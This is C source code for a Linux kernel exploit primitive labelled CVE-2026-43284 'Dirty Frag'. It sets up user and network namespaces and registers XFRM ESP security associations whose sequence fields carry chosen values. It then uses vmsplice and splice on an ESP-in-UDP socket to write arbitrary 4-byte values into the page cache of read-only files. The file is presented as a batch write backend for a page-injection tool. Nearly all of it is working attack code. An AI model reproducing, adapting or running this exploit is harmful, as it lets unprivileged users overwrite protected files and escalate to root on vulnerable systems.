/*
 * dirtyfrag_write4.c -- CVE-2026-43284 Dirty Frag ESP write primitive
 *
 * Based on 0xBlackash/CVE-2026-43284 reference implementation.
 * Architecture: single fork, child does unshare + batch SA + writes.
 *
 * For page_inject integration: the parent sends a batch of (offset, value)
 * pairs via pipe, child processes them all in one namespace session.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <sched.h>
#include <errno.h>
#include <signal.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/uio.h>
#include <sys/mman.h>
#include <sys/ioctl.h>
#include <netinet/in.h>
#include <net/if.h>
#include <linux/udp.h>
#include <linux/xfrm.h>
#include <linux/netlink.h>
#include <linux/rtnetlink.h>
#include <arpa/inet.h>

#include "dirtyfrag_write4.h"

#ifndef UDP_ENCAP_ESPINUDP
#define UDP_ENCAP_ESPINUDP 2
#endif
#ifndef SOL_UDP
#define SOL_UDP 17
#endif

#define ENC_PORT 4500

/* Globals for page_inject integration */
int   g_df_target_fd = -1;
off_t g_df_target_foff = 0;

static int spi_base = 0xDF000000;

/* ---- namespace setup (matching reference impl) ---- */
static int write_proc(const char *path, const char *buf) {
    int fd = open(path, O_WRONLY);
    if (fd < 0) return -1;
    int n = write(fd, buf, strlen(buf));
    close(fd);
    return n;
}

static void setup_userns_netns(void) {
    uid_t real_uid = getuid();
    gid_t real_gid = getgid();
    if (unshare(CLONE_NEWUSER | CLONE_NEWNET) < 0) _exit(1);
    write_proc("/proc/self/setgroups", "deny");
    char map[64];
    snprintf(map, sizeof(map), "0 %u 1", real_uid);
    write_proc("/proc/self/uid_map", map);
    snprintf(map, sizeof(map), "0 %u 1", real_gid);
    write_proc("/proc/self/gid_map", map);

    /* Bring loopback up via ioctl */
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s >= 0) {
        struct ifreq ifr;
        memset(&ifr, 0, sizeof(ifr));
        strncpy(ifr.ifr_name, "lo", IFNAMSIZ);
        ioctl(s, SIOCGIFFLAGS, &ifr);
        ifr.ifr_flags |= IFF_UP | IFF_RUNNING;
        ioctl(s, SIOCSIFFLAGS, &ifr);
        close(s);
    }
}

/* ---- XFRM SA helpers ---- */
static void put_attr(struct nlmsghdr *nlh, int type, const void *data, size_t len) {
    struct rtattr *rta = (struct rtattr *)((char *)nlh + NLMSG_ALIGN(nlh->nlmsg_len));
    rta->rta_type = type;
    rta->rta_len  = RTA_LENGTH(len);
    memcpy(RTA_DATA(rta), data, len);
    nlh->nlmsg_len = NLMSG_ALIGN(nlh->nlmsg_len) + RTA_ALIGN(rta->rta_len);
}

static int add_xfrm_sa(int sk, uint32_t spi, uint32_t patch_seqhi) {
    char buf[4096];
    memset(buf, 0, sizeof(buf));
    struct nlmsghdr *nlh = (struct nlmsghdr *)buf;
    nlh->nlmsg_type  = XFRM_MSG_NEWSA;
    nlh->nlmsg_flags = NLM_F_REQUEST | NLM_F_ACK;
    nlh->nlmsg_pid   = getpid();
    nlh->nlmsg_seq   = spi;
    nlh->nlmsg_len   = NLMSG_LENGTH(sizeof(struct xfrm_usersa_info));

    struct xfrm_usersa_info *xs = (struct xfrm_usersa_info *)NLMSG_DATA(nlh);
    xs->id.daddr.a4 = inet_addr("127.0.0.1");
    xs->id.spi      = htonl(spi);
    xs->id.proto    = IPPROTO_ESP;
    xs->saddr.a4    = inet_addr("127.0.0.1");
    xs->family      = AF_INET;
    xs->mode        = XFRM_MODE_TRANSPORT;
    xs->replay_window = 0;
    xs->flags       = XFRM_STATE_ESN;
    xs->lft.soft_byte_limit   = (uint64_t)-1;
    xs->lft.hard_byte_limit   = (uint64_t)-1;
    xs->lft.soft_packet_limit = (uint64_t)-1;
    xs->lft.hard_packet_limit = (uint64_t)-1;
    xs->sel.family  = AF_INET;

    /* auth: hmac(sha256) */
    {
        char ab[sizeof(struct xfrm_algo_auth) + 32];
        memset(ab, 0, sizeof(ab));
        struct xfrm_algo_auth *aa = (struct xfrm_algo_auth *)ab;
        strncpy(aa->alg_name, "hmac(sha256)", sizeof(aa->alg_name)-1);
        aa->alg_key_len   = 32 * 8;
        aa->alg_trunc_len = 128;
        memset(aa->alg_key, 0xAA, 32);
        put_attr(nlh, XFRMA_ALG_AUTH_TRUNC, ab, sizeof(ab));
    }
    /* enc: cbc(aes) */
    {
        char ab[sizeof(struct xfrm_algo) + 16];
        memset(ab, 0, sizeof(ab));
        struct xfrm_algo *ea = (struct xfrm_algo *)ab;
        strncpy(ea->alg_name, "cbc(aes)", sizeof(ea->alg_name)-1);
        ea->alg_key_len = 16 * 8;
        memset(ea->alg_key, 0xBB, 16);
        put_attr(nlh, XFRMA_ALG_CRYPT, ab, sizeof(ab));
    }
    /* UDP encap */
    {
        struct xfrm_encap_tmpl enc;
        memset(&enc, 0, sizeof(enc));
        enc.encap_type  = UDP_ENCAP_ESPINUDP;
        enc.encap_sport = htons(ENC_PORT);
        enc.encap_dport = htons(ENC_PORT);
        put_attr(nlh, XFRMA_ENCAP, &enc, sizeof(enc));
    }
    /* ESN replay state */
    {
        char eb[sizeof(struct xfrm_replay_state_esn) + 4];
        memset(eb, 0, sizeof(eb));
        struct xfrm_replay_state_esn *esn = (struct xfrm_replay_state_esn *)eb;
        esn->bmp_len       = 1;
        esn->seq           = 100;
        esn->seq_hi        = patch_seqhi;
        esn->replay_window = 32;
        put_attr(nlh, XFRMA_REPLAY_ESN_VAL, eb, sizeof(eb));
    }

    if (send(sk, nlh, nlh->nlmsg_len, 0) < 0) return -1;
    char rbuf[4096];
    int n = recv(sk, rbuf, sizeof(rbuf), 0);
    if (n > 0) {
        struct nlmsghdr *rh = (struct nlmsghdr *)rbuf;
        if (rh->nlmsg_type == NLMSG_ERROR) {
            struct nlmsgerr *e = NLMSG_DATA(rh);
            if (e->error) return -1;
        }
    }
    return 0;
}

static int do_one_write(const char *path, off_t offset, uint32_t spi) {
    int sk_recv = socket(AF_INET, SOCK_DGRAM, 0);
    if (sk_recv < 0) return -1;
    int one = 1;
    setsockopt(sk_recv, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
    struct sockaddr_in sa = {
        .sin_family = AF_INET, .sin_port = htons(ENC_PORT),
        .sin_addr.s_addr = inet_addr("127.0.0.1"),
    };
    bind(sk_recv, (struct sockaddr*)&sa, sizeof(sa));
    int encap = UDP_ENCAP_ESPINUDP;
    setsockopt(sk_recv, IPPROTO_UDP, UDP_ENCAP, &encap, sizeof(encap));

    int sk_send = socket(AF_INET, SOCK_DGRAM, 0);
    connect(sk_send, (struct sockaddr*)&sa, sizeof(sa));

    int file_fd = open(path, O_RDONLY);
    if (file_fd < 0) { close(sk_send); close(sk_recv); return -1; }

    int pfd[2];
    pipe(pfd);

    uint8_t hdr[24];
    *(uint32_t*)(hdr + 0) = htonl(spi);
    *(uint32_t*)(hdr + 4) = htonl(200); /* seq */
    memset(hdr + 8, 0xCC, 16); /* IV */

    struct iovec iov_h = { .iov_base = hdr, .iov_len = 24 };
    vmsplice(pfd[1], &iov_h, 1, 0);

    off_t off = offset;
    splice(file_fd, &off, pfd[1], NULL, 16, SPLICE_F_MOVE);
    ssize_t s = splice(pfd[0], NULL, sk_send, NULL, 40, SPLICE_F_MOVE);

    close(file_fd); close(pfd[0]); close(pfd[1]);
    close(sk_send); close(sk_recv);
    return (s == 40) ? 0 : -1;
}

/* ---- Public API ---- */

/*
 * dirtyfrag_write4_batch -- Write multiple 4-byte values in one fork.
 * Called from inject_blob when DIRTY_FRAG backend is selected.
 */
int dirtyfrag_write4_batch(const char *path, struct df_write_req *reqs, int count) {
    pid_t child = fork();
    if (child < 0) return -1;

    if (child == 0) {
        /* Child: setup namespace, register all SAs, then trigger writes */
        setup_userns_netns();
        usleep(10000); /* 10ms settle */

        int nlsk = socket(AF_NETLINK, SOCK_RAW, NETLINK_XFRM);
        if (nlsk < 0) _exit(1);
        struct sockaddr_nl nl = { .nl_family = AF_NETLINK };
        bind(nlsk, (struct sockaddr*)&nl, sizeof(nl));

        /* Phase 1: register all SAs */
        for (int i = 0; i < count; i++) {
            uint32_t spi = spi_base + i;
            if (add_xfrm_sa(nlsk, spi, reqs[i].value) < 0) {
                _exit(2);
            }
        }
        close(nlsk);

        /* Phase 2: trigger all writes */
        for (int i = 0; i < count; i++) {
            uint32_t spi = spi_base + i;
            if (do_one_write(path, reqs[i].offset, spi) < 0) {
                _exit(3);
            }
        }
        _exit(0);
    }

    int status;
    waitpid(child, &status, 0);
    spi_base += count;
    return (WIFEXITED(status) && WEXITSTATUS(status) == 0) ? 0 : -1;
}

/*
 * dirtyfrag_write4 -- Single 4-byte write (compatibility wrapper).
 * For page_inject: uses g_df_target_fd's path and g_df_target_foff.
 * NOTE: This is slow (one fork per call). Use batch mode when possible.
 */
char g_df_path[1024] = "";

void dirtyfrag_set_path(const char *path) {
    strncpy(g_df_path, path, sizeof(g_df_path) - 1);
}

int dirtyfrag_write4(void *addr, uint32_t value) {
    (void)addr;
    /* ESP seq_hi is stored big-endian in page cache, so swap bytes */
    uint32_t be_value = __builtin_bswap32(value);
    struct df_write_req req = { .offset = g_df_target_foff, .value = be_value };
    return dirtyfrag_write4_batch(g_df_path, &req, 1);
}

void dirtyfrag_cleanup(void) {
    /* Nothing to clean up - no persistent child */
}
